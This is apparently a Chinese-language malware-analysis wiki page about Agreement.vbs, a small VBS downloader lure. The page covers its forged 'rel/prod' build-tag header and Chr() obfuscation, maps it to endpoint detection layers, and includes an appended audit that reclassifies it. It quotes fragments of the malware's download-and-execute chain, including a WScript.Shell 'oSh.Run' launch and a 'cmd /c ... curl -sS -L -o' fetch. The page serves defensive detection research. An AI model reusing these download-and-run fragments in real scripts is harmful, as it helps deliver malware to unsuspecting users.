---
title: "Windows 2026-12 Olympic（CHV-Agent，首次入库）协议诱饵 Agreement.vbs（伪造 rel/prod 工程构建头 + 精简 2.5 KB 投毒实样）"
type: sample-analysis
track: 其他用户行为诱骗
platform: Windows
family: "Olympic-CHVAgent-VBS"
sha256: af6bdd2ffe4b345b4f71274a9406f81e4a76600c944681b00a15eba0c56b1ad0
first_seen: "2026-12-02"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\af6bdd2ffe4b345b\\af6bdd2ffe4b345b4f71274a9406f81e4a76600c944681b00a15eba0c56b1ad0.vbs"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\af6bdd2ffe4b345b4f71274a9406f81e4a76600c944681b00a15eba0c56b1ad0.zip"
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
attack_surface: ["WSH VBS downloader", "remote payload execution"]
coercion_mechanisms: ["agreement-name attachment lure"]
evasion_techniques: ["forged CI/CD build-tag header", "Chr()-based string obfuscation"]
solvable_layers: ["HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: apt_spearphish_chain
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
---
# Windows 2026-12 Olympic（CHV-Agent，首次入库）协议诱饵 Agreement.vbs（伪造 rel/prod 工程构建头 + 精简 2.5 KB 投毒实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `af6bdd2ffe4b345b4f71274a9406f81e4a76600c944681b00a15eba0c56b1ad0` |
| **归档 SHA-256（MalwareBazaar）** | `af6bdd2ffe4b345b4f71274a9406f81e4a76600c944681b00a15eba0c56b1ad0` |
| **原始文件名 / 类型** | `Agreement.vbs` / `vbs`（`2,596` B） |
| **所属赛道 / 平台 / 家族** | `高危权限诱导` / `Windows` / `Olympic-CHVAgent-VBS` |
| **首次捕获日期 / 情报标签** | `2026-12-02` / `Olympic, UKR, vbs` |
| **本地解包实样路径** | [af6bdd2ffe4b345b4f71274a9406f81e4a76600c944681b00a15eba0c56b1ad0.vbs](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/af6bdd2ffe4b345b/af6bdd2ffe4b345b4f71274a9406f81e4a76600c944681b00a15eba0c56b1ad0.vbs) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\af6bdd2ffe4b345b\af6bdd2ffe4b345b4f71274a9406f81e4a76600c944681b00a15eba0c56b1ad0.vbs`) |
| **本地原始加密归档路径** | [af6bdd2ffe4b345b4f71274a9406f81e4a76600c944681b00a15eba0c56b1ad0.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/af6bdd2ffe4b345b4f71274a9406f81e4a76600c944681b00a15eba0c56b1ad0.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\af6bdd2ffe4b345b4f71274a9406f81e4a76600c944681b00a15eba0c56b1ad0.zip`) |
| **挂载父页面** | [[[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控]] |

## 2. 实样深度逆向摘要

2026-12-02 实时捕获的仅 2,596 字节的 **`Olympic`（自标 `CHV-Agent / transport shim`）** 精简合同诱饵 **`Agreement.vbs`**。样本顶部伪造了极具工程规范感的发布注释头 **`' CHV-Agent / transport shim | build tag : 17.4.2114 | channel : rel/prod | note : host helper stays minimal, no policy here`**，整洁遵循 `Option Explicit` 写法，并在验证释放文件非空后通过 `oSh.CurrentDirectory = sStage; oSh.Run sOut & sBin & sOut, 1, False` 启动二阶段载荷，再次印证 2026 年底“零乱码、仿 DevOps 运维脚本”已成为绕过传统熵值检测的主流范式。

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`vbs` / `2,596` 字节
- DevOps 风格伪造发布注释铁证：`' CHV-Agent / transport shim`、`build tag : 17.4.2114 | channel : rel/prod`，全脚本仅 2.5 KB 且结构工整。

## 4. 真实诱导与攻击链还原

以商务协议 `Agreement.vbs` 诱导双击 -> 凭极简 DevOps 风格代码绕过传统混淆检测 -> 下载校验并执行二阶段 `Olympic` 远控载荷。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 不依赖高熵特征，直接针对 `.vbs` 内外部文件下载校验 + `oSh.CurrentDirectory` + `oSh.Run` 落地执行流静态定黑；`HSDR` 阻断 `wscript.exe` 启动新落地二进制。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`medium`）
- **细分诱骗子类 (`deception_subtype`)**：`apt_spearphish_chain`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`HSDR, 3B-Agent` — 样本是纯后台运行的 VBS 下载器，不含任何面向用户的诱骗 UI 文本，因此 SG 门控（UI 文本安全门控）不适用。
- **落盘二进制精确校验**：`SHA-256 = af6bdd2ffe4b345b4f71274a9406f81e4a76600c944681b00a15eba0c56b1ad0` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/af6bdd2ffe4b345b/af6bdd2ffe4b345b4f71274a9406f81e4a76600c944681b00a15eba0c56b1ad0.vbs)

**实证复核摘要**：该样本为 2.5 KB 明文 VBS 投递器，经 WScript.Shell 调用 curl 拉取二进制，校验非空后直接执行；头部伪造 rel/prod 构建号、正文以 Chr() 拆字混淆。字节级行为清晰，但全程无任何诱骗 UI 或权限提示，目录[高危权限诱导]归类缺乏静态依据，宜按 APT 邮件投递链子轨重分类。

**本地磁盘实测证据锚点**：
- 2,596 字节纯文本 VBS，printable_ratio=1.0，sha256_actual 与 MD 记录一致（af6bdd2f…b1ad0）
- text_tail 实测以 `cmd /c ... curl -sS -L -o <sBin> <sUrl>` 下载文件，且仅在文件非空时用 `oSh.Run` 直接执行，形成下载—执行的完整流程

**自查纠偏记录（较旧版报告修正项）**：
- 目录[高危权限诱导]与实测行为不符：样本没有任何权限申请或密码框 UI，只有下载与执行逻辑
- ground_truth.urls 为空，下载地址 sUrl 应为运行期拼接，没有可静态核验的硬编码 C2（命令与控制服务器地址）
- MD 标注 solvable_layers 含 SG，但样本中的文本全部是代码注释，没有任何可供门控的 UI 文本
<!-- CLAUDE_AUDIT_END -->
